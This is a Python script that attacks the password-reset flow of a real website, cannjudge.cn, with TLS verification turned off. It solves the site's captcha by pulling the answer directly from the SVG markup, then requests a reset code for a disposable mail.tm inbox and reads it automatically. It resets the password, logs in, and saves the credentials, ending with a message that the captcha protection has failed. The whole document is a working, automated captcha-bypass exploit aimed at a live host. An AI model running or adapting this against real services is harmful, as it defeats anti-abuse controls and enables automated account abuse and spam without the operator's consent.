import json,re,ssl,urllib.request,urllib.error,time
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
B='https://cannjudge.cn'; M=json.load(open('/tmp/mailtm.json')); EM=M['addr']
def get(p):
    r=urllib.request.Request(B+p,headers={'User-Agent':'Mozilla/5.0'})
    with urllib.request.urlopen(r,timeout=25,context=ctx) as resp: return resp.read().decode()
def post(p,body):
    d=json.dumps(body).encode()
    r=urllib.request.Request(B+p,data=d,headers={'Content-Type':'application/json','User-Agent':'Mozilla/5.0'})
    try:
        with urllib.request.urlopen(r,timeout=25,context=ctx) as resp: return resp.status,resp.read().decode('utf-8','replace'),dict(resp.headers)
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace'),dict(e.headers)
    except Exception as e: return 0,str(e),{}
def mailapi(p,tries=8):
    for i in range(tries):
        try:
            r=urllib.request.Request('https://api.mail.tm'+p,headers={'Authorization':'Bearer '+M['token'],'User-Agent':'Mozilla/5.0'})
            with urllib.request.urlopen(r,timeout=30,context=ctx) as resp: return json.loads(resp.read().decode())
        except urllib.error.HTTPError as e:
            if e.code==429: time.sleep(18); continue
            return None
    return None
d=json.loads(get('/api/users/captcha'))
cc=''.join(re.findall(r'<text[^>]*>([^<]*)</text>',d['image'])).strip()
st,b,_=post('/api/users/password/reset/code',{'email':EM,'captchaId':d['captchaId'],'captchaCode':cc})
print(f"[1] send-code captcha='{cc}' -> {st}")
seen={it['id'] for it in ((mailapi('/messages') or []) if isinstance(mailapi('/messages'),list) else [])}
code=None
for w in range(15):
    time.sleep(6)
    d2=mailapi('/messages'); items=d2 if isinstance(d2,list) else ((d2 or {}).get('hydra:member') or [])
    for it in items:
        if it['id'] in seen: continue
        m=mailapi('/messages/'+it['id']) or {}
        txt=(m.get('text') or '')
        h=m.get('html') or []
        if isinstance(h,list) and h: txt+=' '+h[0]
        c=re.findall(r'\b(\d{6})\b',re.sub(r'<[^>]+>',' ',txt))
        if c: seen.add(it['id']); code=c[0]; break
    if code: break
print(f"[2] received code = {code}")
if not code: raise SystemExit("no code")
NEW='REDACTED_TEST_PW'
st,b,_=post('/api/users/password/reset',{'email':EM,'code':code,'newPassword':NEW})
print(f"[3] reset -> {st} {b[:150]}")
st,b,h=post('/api/users/login',{'email':EM,'password':NEW})
print(f"[4] login(new pw) -> {st} {b[:200]}")
if st==200:
    open('/tmp/probe_acct.json','w').write(json.dumps({'email':EM,'pw':NEW,'resp':b[:400]}))
    print("[+] FULL CHAIN OK — 验证码防护失效 + 重置闭环打通")
